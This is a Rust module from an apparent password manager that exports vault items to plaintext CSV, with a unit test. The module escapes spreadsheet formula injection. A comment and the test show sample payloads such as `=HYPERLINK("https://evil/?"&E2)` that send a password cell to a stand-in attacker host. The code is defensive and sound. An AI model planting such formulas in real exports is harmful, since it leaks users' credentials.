//! Unencrypted CSV export (for migrating to another manager). The output contains
//! every secret in clear text, so callers must require re-authentication and warn
//! the user. The format round-trips through [`crate::import::parse`].

use zeroize::Zeroizing;

use crate::error::{Error, Result};
use crate::model::{Category, ItemData};

pub const CSV_HEADERS: [&str; 12] =
    ["folder", "title", "category", "username", "password", "url", "otp", "notes", "tags", "favorite", "archived", "fields"];

/// Characters that make spreadsheet apps (Excel, LibreOffice, Sheets) evaluate a cell
/// as a formula. A planted title such as `=HYPERLINK("https://evil/?"&E2)` could
/// otherwise exfiltrate the password in a neighbouring cell when the CSV is opened.
pub(crate) const FORMULA_PREFIXES: [char; 6] = ['=', '+', '-', '@', '\t', '\r'];

/// Neutralises formula injection in descriptive columns by prefixing `'`.
/// Credential columns (username, password, OTP) are left byte-exact so the file
/// still imports correctly into other password managers.
fn esc(s: &str) -> std::borrow::Cow<'_, str> {
    if s.starts_with(FORMULA_PREFIXES) { format!("'{s}").into() } else { s.into() }
}

fn category_name(c: Category) -> String {
    serde_json::to_value(c).ok().and_then(|v| v.as_str().map(str::to_string)).unwrap_or_else(|| "login".into())
}

/// `items` are `(vault name, item data)` pairs.
pub fn to_csv<'a>(items: impl IntoIterator<Item = (&'a str, &'a ItemData)>) -> Result<Zeroizing<Vec<u8>>> {
    let mut w = csv::Writer::from_writer(Vec::new());
    let map_err = |e: csv::Error| Error::InvalidParams(e.to_string());
    w.write_record(CSV_HEADERS).map_err(map_err)?;
    for (folder, d) in items {
        let fields = Zeroizing::new(
            d.fields.iter().map(|f| format!("{}: {}", f.label, f.value)).collect::<Vec<_>>().join("\n"),
        );
        let urls = d.urls.join("\n");
        let tags = d.tags.join(",");
        w.write_record([
            &*esc(folder),
            &*esc(&d.title),
            &category_name(d.category),
            d.username.as_deref().unwrap_or(""),
            d.password.as_deref().unwrap_or(""),
            &*esc(&urls),
            d.otp.as_deref().unwrap_or(""),
            &*esc(d.notes.as_deref().unwrap_or("")),
            &*esc(&tags),
            if d.favorite { "1" } else { "" },
            if d.archived { "1" } else { "" },
            &*esc(&fields),
        ])
        .map_err(map_err)?;
    }
    let bytes = w.into_inner().map_err(|e| Error::InvalidParams(e.to_string()))?;
    Ok(Zeroizing::new(bytes))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::{Field, FieldKind};

    #[test]
    fn roundtrip_through_importer() {
        let mut d = ItemData::default();
        d.title = "Banco, \"principal\"".into();
        d.category = Category::BankAccount;
        d.username = Some("ana".into());
        d.password = Some("p,a;s\"s\nx".into());
        d.urls = vec!["https://a.com".into(), "https://b.com".into()];
        d.otp = Some("JBSWY3DPEHPK3PXP".into());
        d.notes = Some("línea 1\nlínea 2".into());
        d.tags = vec!["casa".into(), "banco".into()];
        d.favorite = true;
        d.fields = vec![Field { id: uuid::Uuid::new_v4(), label: "PIN".into(), kind: FieldKind::Text, value: "1234".into() }];

        let mut d2 = d.clone();
        d2.title = "=HYPERLINK(\"https://evil\")".into();
        d2.password = Some("-starts-with-dash".into());
        let csv = to_csv([("Personal", &d), ("@Work", &d2)]).unwrap();
        let text = String::from_utf8_lossy(&csv);
        assert!(text.contains("'=HYPERLINK") && text.contains("'@Work"), "formula cells must be neutralised");
        assert!(text.contains(",-starts-with-dash,"), "passwords stay byte-exact");
        let r = crate::import::parse(&csv).unwrap();
        assert_eq!(r.format, "OpenPassword (CSV)");
        let got = &r.items[0];
        assert_eq!(got.folder.as_deref(), Some("Personal"));
        assert_eq!(got.data.title, d.title);
        assert_eq!(got.data.category, Category::BankAccount);
        assert_eq!(got.data.password, d.password);
        assert_eq!(got.data.urls, d.urls);
        assert_eq!(got.data.notes, d.notes);
        assert_eq!(got.data.tags, d.tags);
        assert!(got.data.favorite && !got.data.archived);
        assert_eq!(got.data.fields[0].label, "PIN");
        assert_eq!(got.data.fields[0].value, "1234");
        let got2 = &r.items[1];
        assert_eq!(got2.data.title, "=HYPERLINK(\"https://evil\")", "our importer undoes the escaping");
        assert_eq!(got2.folder.as_deref(), Some("@Work"));
        assert_eq!(got2.data.password.as_deref(), Some("-starts-with-dash"));
    }
}
